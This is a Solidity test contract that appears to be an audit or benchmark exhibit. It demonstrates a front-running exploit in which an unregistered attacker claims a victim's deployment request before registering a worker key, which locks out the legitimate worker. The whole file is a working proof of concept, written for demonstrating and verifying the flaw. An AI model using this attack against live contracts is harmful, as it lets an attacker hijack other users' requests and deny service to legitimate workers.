// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_149_L02_r1 is ExhibitHarness {
    address constant LEGIT_WORKER = address(0x4d6585D89F889F29f77fd7Dd71864269BA1B31df);
    address constant VICTIM = address(0xCAFE);
    address constant ATTACKER = address(0xB0B);

    function _createDeploymentRequest(bytes32 pid, string memory prop) private returns (bytes32) {
        vm.prank(VICTIM);
        return blueprint.createProjectIDAndDeploymentRequest(pid, prop, "https://server.example");
    }

    function _claim(address who, bytes32 pid, bytes32 req) private returns (bool) {
        vm.prank(who);
        return _probe(
            "legitWorkerClaims",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pid, req)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        // Legitimate worker registers a public key.
        vm.prank(LEGIT_WORKER);
        blueprint.setWorkerPublicKey(hex"1234");

        // Baseline: legitimate worker can claim a fresh deployment request.
        bytes32 pid1 = keccak256("project-1");
        bytes32 req1 = _createDeploymentRequest(pid1, "proposal-1");
        bool okBefore = _claim(LEGIT_WORKER, pid1, req1);
        assertTrue(okBefore, "baseline claim failed");

        // Victim creates another request; unregistered attacker claims it first.
        bytes32 pid2 = keccak256("project-2");
        bytes32 req2 = _createDeploymentRequest(pid2, "proposal-2");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Attacker registers a worker key only after claiming.
        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"5678");

        (, address assigned) = blueprint.requestDeploymentStatus(req2);
        assertEq(assigned, ATTACKER, "attacker not assigned");

        // Legitimate worker's fresh claim now reverts.
        bool okAfter = _claim(LEGIT_WORKER, pid2, req2);
        assertFalse(okAfter, "legit worker still able to claim");
    }
}
